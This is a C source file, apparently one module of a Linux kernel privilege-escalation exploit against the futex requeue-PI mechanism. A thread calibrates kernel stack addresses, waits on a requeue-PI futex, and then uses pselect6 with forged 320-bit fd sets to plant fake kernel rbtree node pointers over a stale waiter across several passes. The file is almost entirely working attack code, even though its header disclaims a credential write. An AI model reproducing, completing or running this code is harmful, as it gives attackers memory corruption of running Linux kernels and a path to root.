/* Offline component: same W pthread calibrates, waits, then reuses its
 * kernel-stack location through pselect. This file has no requeue caller,
 * scheduler consumer, credential write, or executable entry point.
 */
#define _GNU_SOURCE
#include "w_reuse.h"

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/timerfd.h>
#include <time.h>
#include <unistd.h>

#define FUTEX_LOCK_PI_PRIVATE_LOCAL (6 | 128)
#define FUTEX_UNLOCK_PI_PRIVATE_LOCAL (7 | 128)
#define FUTEX_WAIT_REQUEUE_PI_PRIVATE_LOCAL (11 | 128)
#define FUTEX_OWNER_TID_MASK_LOCAL 0x3fffffffU

struct fdset320 {
    uint64_t words[5];
};

_Static_assert(sizeof(struct fdset320) == 40, "320-bit fdset required");

static int kernel_ptr(uint64_t p) {
    return p >= 0xffff000000000000ULL && p < UINT64_MAX - 4095 &&
           (p & 7U) == 0;
}

static int fake_node_shape(uint64_t parent, uint64_t right, uint64_t left,
                           uint64_t waiter, int allow_leaf) {
    uint64_t clean_parent = parent & ~3ULL;
    if (!kernel_ptr(clean_parent) || clean_parent == waiter ||
        (right && left))
        return 0;
    if (!right && !left) return allow_leaf;
    uint64_t child = right ? right : left;
    return kernel_ptr(child) && child != waiter;
}

static int wait_flag(const _Atomic int *flag, const _Atomic int *abort,
                     unsigned max_ms) {
    const struct timespec nap = {.tv_sec = 0, .tv_nsec = 1000000};
    unsigned elapsed = 0;
    for (;;) {
        if (atomic_load_explicit(abort, memory_order_acquire)) return -2;
        int value = atomic_load_explicit(flag, memory_order_acquire);
        if (value < 0) return -1;
        if (value > 0) return 0;
        if (max_ms && ++elapsed >= max_ms) return -1;
        nanosleep(&nap, NULL);
    }
}

static __attribute__((noreturn)) void park_thread(void) {
    const struct timespec nap = {.tv_sec = 3600, .tv_nsec = 0};
    for (;;) (void)nanosleep(&nap, NULL);
}

static void fill_sets(const struct w_reuse_context *w,
                      struct fdset320 *in, struct fdset320 *out,
                      struct fdset320 *ex, unsigned pass) {
    memset(in, 0, sizeof(*in));
    memset(out, 0, sizeof(*out));
    memset(ex, 0, sizeof(*ex));
    in->words[4] = 1ULL << 63;     /* fd 319 selects the small 40-byte path. */
    out->words[1] = pass == 0 ? w->parent_value :
                    pass == 1 ? w->second_parent_value :
                                w->third_parent_value;
    out->words[2] = pass == 0 ? w->right_value :
                    pass == 1 ? w->second_right_value :
                                w->third_right_value;
    out->words[3] = pass == 0 ? w->left_value :
                    pass == 1 ? w->second_left_value :
                                w->third_left_value;
    ex->words[2] = w->main_task;
    ex->words[3] = pass == 0 ? w->calibration.fdset :
                   pass == 1 ? w->second_fdset : w->third_fdset;
}

static int prepare_quiet_fds(void) {
    int timer = timerfd_create(CLOCK_MONOTONIC, TFD_CLOEXEC);
    if (timer < 0) return -1;
    for (int fd = 64; fd < 320; fd++) {
        if (fd == timer) continue;
        errno = 0;
        if (fcntl(fd, F_GETFD) >= 0 || errno != EBADF) {
            printf("W_FDS occupied=%d errno=%d\n", fd, errno);
            for (int prior = 64; prior < fd; prior++)
                if (prior != timer) close(prior);
            close(timer);
            return -1;
        }
        if (dup3(timer, fd, O_CLOEXEC) < 0) {
            printf("W_FDS dup_failed=%d errno=%d\n", fd, errno);
            for (int prior = 64; prior < fd; prior++)
                if (prior != timer) close(prior);
            close(timer);
            return -1;
        }
    }
    return timer;
}

static void close_quiet_fds(int timer) {
    for (int fd = 64; fd < 320; fd++) close(fd);
    if (timer < 64 || timer >= 320) close(timer);
}

static void unlock_chain_before_requeue(struct w_reuse_context *w) {
    errno = 0;
    long ret = syscall(SYS_futex, w->chain_pi_word,
                       FUTEX_UNLOCK_PI_PRIVATE_LOCAL, 0, NULL, NULL, 0);
    printf("W_CLEANUP_UNLOCK_L1 ret=%ld errno=%d\n", ret, errno);
    if (ret != 0) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    close_quiet_fds(w->timer_fd);
    atomic_store_explicit(&w->stage, W_REUSE_CLEAN_EXIT, memory_order_release);
}

static int fdset_baseline(const struct w_reuse_context *w, unsigned pass) {
    struct fdset320 in, out, ex, zero = {0};
    fill_sets(w, &in, &out, &ex, pass);
    struct timespec timeout = {.tv_sec = 0, .tv_nsec = 20000000};
    errno = 0;
    long ret = syscall(SYS_pselect6, 320, &in, &out, &ex, &timeout, NULL);
    int saved_errno = errno;
    int ok = ret == 0 && memcmp(&in, &zero, sizeof(zero)) == 0 &&
             memcmp(&out, &zero, sizeof(zero)) == 0 &&
             memcmp(&ex, &zero, sizeof(zero)) == 0;
    printf("W_FDSET_BASELINE stage=%d ret=%ld errno=%d masks_cleared=%d\n",
           (int)pass, ret, saved_errno, ok);
    return ok ? 0 : -1;
}

static void *finish_post_requeue_cleanup(struct w_reuse_context *w) {
    /* No thread or lock teardown is allowed until the controller has
     * independently gated the final zero-write and authorizes normal PI
     * handoff.  A timeout/error after the stale waiter exists parks instead
     * of attempting an unsafe cleanup. */
    if (wait_flag(&w->go_post_cleanup, &w->abort_pre_requeue, 0) != 0)
        park_thread();
    atomic_store_explicit(&w->stage, W_REUSE_POST_CLEANUP_ENTER,
                          memory_order_release);
    errno = 0;
    w->post_cleanup_unlock_return =
        syscall(SYS_futex, w->chain_pi_word, FUTEX_UNLOCK_PI_PRIVATE_LOCAL,
                0, NULL, NULL, 0);
    w->post_cleanup_unlock_errno = errno;
    if (w->post_cleanup_unlock_return != 0) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    close_quiet_fds(w->timer_fd);
    atomic_store_explicit(&w->stage, W_REUSE_CLEAN_EXIT,
                          memory_order_release);
    return NULL;
}

void *w_reuse_thread(void *opaque) {
    struct w_reuse_context *w = opaque;
    if (!w || !w->source_word || !w->target_pi_word || !w->chain_pi_word ||
        (w->planned_passes != 2U && w->planned_passes != 3U))
        return NULL;
    w->tid = (pid_t)syscall(SYS_gettid);
    w->calibration_result = capture_stack(&w->calibration);
    if (w->calibration_result != 0 || w->calibration.tid != w->tid ||
        !kernel_ptr(w->calibration.task) ||
        w->calibration.task == w->main_task ||
        !kernel_ptr(w->calibration.waiter) ||
        !kernel_ptr(w->calibration.fdset) ||
        w->calibration.waiter <= w->calibration.fdset ||
        w->calibration.waiter - w->calibration.fdset != 0x30 ||
        !kernel_ptr(w->main_task) ||
        !fake_node_shape(w->parent_value, w->right_value, w->left_value,
                         w->calibration.waiter, 0)) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        return NULL;
    }
    w->timer_fd = prepare_quiet_fds();
    if (w->timer_fd < 0 || fdset_baseline(w, 0) != 0) {
        if (w->timer_fd >= 0) close_quiet_fds(w->timer_fd);
        w->baseline_result = -1;
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        return NULL;
    }
    w->baseline_result = 0;
    atomic_store_explicit(&w->stage, W_REUSE_CALIBRATED, memory_order_release);
    int chain_go = wait_flag(&w->go_chain_lock, &w->abort_pre_requeue, 10000);
    if (chain_go != 0) {
        close_quiet_fds(w->timer_fd);
        atomic_store_explicit(&w->stage,
                              chain_go == -2 ? W_REUSE_CLEAN_EXIT : W_REUSE_ERROR,
                              memory_order_release);
        return NULL;
    }
    errno = 0;
    long chain_ret = syscall(SYS_futex, w->chain_pi_word,
                             FUTEX_LOCK_PI_PRIVATE_LOCAL, 0, NULL, NULL, 0);
    if (chain_ret != 0) {
        printf("W_CHAIN_LOCK ret=%ld errno=%d\n", chain_ret, errno);
        if ((atomic_load_explicit(
                 (_Atomic uint32_t *)(void *)w->chain_pi_word,
                 memory_order_acquire) & FUTEX_OWNER_TID_MASK_LOCAL) ==
            (uint32_t)w->tid) {
            unlock_chain_before_requeue(w);
            return NULL;
        }
        close_quiet_fds(w->timer_fd);
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        return NULL;
    }
    atomic_store_explicit(&w->stage, W_REUSE_CHAIN_HELD, memory_order_release);
    if (wait_flag(&w->go_source_wait, &w->abort_pre_requeue, 0) != 0) {
        unlock_chain_before_requeue(w);
        return NULL;
    }
    struct timespec deadline;
    if (clock_gettime(CLOCK_MONOTONIC, &deadline) != 0) {
        puts("W_WAIT_CLOCK failed before requeue");
        unlock_chain_before_requeue(w);
        return NULL;
    }
    deadline.tv_sec += 2;
    atomic_store_explicit(&w->stage, W_REUSE_WAIT_ENTER, memory_order_release);
    fprintf(stderr, "WREUSE wait_enter src=0x%08x tgt=0x%08x\n", *(volatile uint32_t *)w->source_word, *(volatile uint32_t *)w->target_pi_word); fflush(NULL);
    errno = 0;
    w->wait_return = syscall(SYS_futex, w->source_word,
                             FUTEX_WAIT_REQUEUE_PI_PRIVATE_LOCAL, 0,
                             &deadline, w->target_pi_word, 0);
    w->wait_errno = errno;
    fprintf(stderr, "WREUSE wait_return ret=%ld errno=%d src=0x%08x tgt=0x%08x\n", w->wait_return, w->wait_errno, *(volatile uint32_t *)w->source_word, *(volatile uint32_t *)w->target_pi_word); fflush(NULL);
    atomic_store_explicit(&w->stage, W_REUSE_WAIT_RETURN, memory_order_release);
    if (atomic_load_explicit(&w->abort_pre_requeue, memory_order_acquire) ||
        wait_flag(&w->go_reuse_select, &w->abort_pre_requeue, 0) != 0) {
        unlock_chain_before_requeue(w);
        return NULL;
    }
    struct fdset320 in, out, ex;
    fill_sets(w, &in, &out, &ex, 0);
    struct timespec timeout = {.tv_sec = 1, .tv_nsec = 0};
    atomic_store_explicit(&w->stage, W_REUSE_SELECT_ENTER, memory_order_release);
    errno = 0;
    fprintf(stderr, "WREUSE select_enter\n"); fflush(NULL);
    w->select_return = syscall(SYS_pselect6, 320, &in, &out, &ex, &timeout, NULL);
    w->select_errno = errno;
    fprintf(stderr, "WREUSE select_return ret=%ld errno=%d\n", w->select_return, w->select_errno); fflush(NULL);
    memcpy(w->select_read_words, in.words, sizeof(w->select_read_words));
    atomic_store_explicit(&w->stage, W_REUSE_SELECT_RETURN, memory_order_release);
    if (wait_flag(&w->go_second_calibration, &w->abort_pre_requeue, 0) != 0)
        park_thread();
    w->second_calibration_result =
        capture_select_again(w->tid, w->calibration.fdset);
    if (w->second_calibration_result != 0) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    w->second_fdset = w->calibration.fdset;
    atomic_store_explicit(&w->stage, W_REUSE_SECOND_CALIBRATED,
                          memory_order_release);
    if (wait_flag(&w->go_second_select, &w->abort_pre_requeue, 0) != 0)
        park_thread();
    if (!fake_node_shape(w->second_parent_value, w->second_right_value,
                         w->second_left_value, w->calibration.waiter, 1) ||
        w->second_fdset != w->calibration.fdset) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    w->second_baseline_result = fdset_baseline(w, 1);
    if (w->second_baseline_result != 0) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    struct fdset320 in2, out2, ex2;
    fill_sets(w, &in2, &out2, &ex2, 1);
    struct timespec timeout2 = {.tv_sec = 3, .tv_nsec = 0};
    atomic_store_explicit(&w->stage, W_REUSE_SECOND_SELECT_ENTER,
                          memory_order_release);
    errno = 0;
    w->second_select_return =
        syscall(SYS_pselect6, 320, &in2, &out2, &ex2, &timeout2, NULL);
    w->second_select_errno = errno;
    memcpy(w->second_select_read_words, in2.words,
           sizeof(w->second_select_read_words));
    atomic_store_explicit(&w->stage, W_REUSE_SECOND_SELECT_RETURN,
                          memory_order_release);
    if (w->planned_passes == 2U)
        return finish_post_requeue_cleanup(w);
    if (wait_flag(&w->go_third_calibration, &w->abort_pre_requeue, 0) != 0)
        park_thread();
    w->third_calibration_result =
        capture_select_again(w->tid, w->calibration.fdset);
    if (w->third_calibration_result != 0) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    w->third_fdset = w->calibration.fdset;
    atomic_store_explicit(&w->stage, W_REUSE_THIRD_CALIBRATED,
                          memory_order_release);
    if (wait_flag(&w->go_third_select, &w->abort_pre_requeue, 0) != 0)
        park_thread();
    if (!fake_node_shape(w->third_parent_value, w->third_right_value,
                         w->third_left_value, w->calibration.waiter, 1) ||
        w->third_fdset != w->calibration.fdset) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    w->third_baseline_result = fdset_baseline(w, 2);
    if (w->third_baseline_result != 0) {
        atomic_store_explicit(&w->stage, W_REUSE_ERROR, memory_order_release);
        park_thread();
    }
    struct fdset320 in3, out3, ex3;
    fill_sets(w, &in3, &out3, &ex3, 2);
    struct timespec timeout3 = {.tv_sec = 5, .tv_nsec = 0};
    atomic_store_explicit(&w->stage, W_REUSE_THIRD_SELECT_ENTER,
                          memory_order_release);
    errno = 0;
    w->third_select_return =
        syscall(SYS_pselect6, 320, &in3, &out3, &ex3, &timeout3, NULL);
    w->third_select_errno = errno;
    memcpy(w->third_select_read_words, in3.words,
           sizeof(w->third_select_read_words));
    atomic_store_explicit(&w->stage, W_REUSE_THIRD_SELECT_RETURN,
                          memory_order_release);

    return finish_post_requeue_cleanup(w);
}
